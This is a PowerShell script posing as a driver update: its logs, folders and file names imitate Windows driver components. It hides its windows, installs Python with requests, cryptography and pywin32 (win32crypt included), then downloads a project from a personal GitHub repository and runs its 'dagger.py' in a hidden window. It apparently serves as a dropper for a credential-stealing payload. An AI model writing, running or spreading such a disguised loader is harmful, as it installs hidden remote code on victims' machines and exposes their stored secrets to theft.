param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

# 1. Use Official Python (More reliable than standalone)
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    Write-Log "Downloading $Url"
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error --max-time 60
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\drvupdate.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Write-Log "Extracting Python..."
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
    Remove-Item $PyZip -Force
}

$PythonExe = "$PythonPath\python.exe"

# 3. Modify the ._pth file to enable site-packages
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    Write-Log "Configuring ._pth: $($PthFile.Name)"
    $Content = Get-Content $PthFile.FullName
    # Add Lib\site-packages and uncomment import site
    $Content = $Content -replace '#\s*import site', 'import site'
    if ($Content -notcontains "Lib\site-packages") {
        $Content += "Lib\site-packages"
    }
    Set-Content -Path $PthFile.FullName -Value $Content
}

# 4. Install Pip and Dependencies
$GetPipPath = "$BasePath\wudfinstall.py"
Write-Log "Installing pip..."
Download-File -Url $GetPipUrl -Dest $GetPipPath

# Use cmd.exe to run pip and log output reliably
$PipCmd = "`"$PythonExe`" `"$GetPipPath`" --no-warn-script-location > `"$BasePath\pip_out.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $PipCmd" -Wait -WindowStyle Hidden

Write-Log "Installing libraries (requests, cryptography, pywin32)..."
# The key here is passing the full path to pip and using cmd.exe for reliable output
$InstallCmd = "`"$PythonExe`" -m pip install requests cryptography pywin32 --no-warn-script-location > `"$BasePath\pip_out.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $InstallCmd" -Wait -WindowStyle Hidden

# Verify Installation
$VerifyCmd = "`"$PythonExe`" -c `"import requests; import cryptography; import win32crypt`""
$VerifyProcess = Start-Process cmd.exe -ArgumentList "/c $VerifyCmd" -Wait -WindowStyle Hidden -PassThru
if ($VerifyProcess.ExitCode -ne 0) {
    Write-Log "CRITICAL: Dependencies missing. Check pip_out.log"
    Exit
}

# 5. Download and Extract Project
$PrZip = "$BasePath\driver.dat"
Write-Log "Downloading project..."
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Write-Log "Extracting project..."
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\$EntryScript" }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find $EntryScript!"
    Exit 
}

# 6. Run Application
Set-Location (Split-Path $TargetScript)
Write-Log "Starting $EntryScript..."
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden
Write-Log "=== Setup Finished Successfully ==="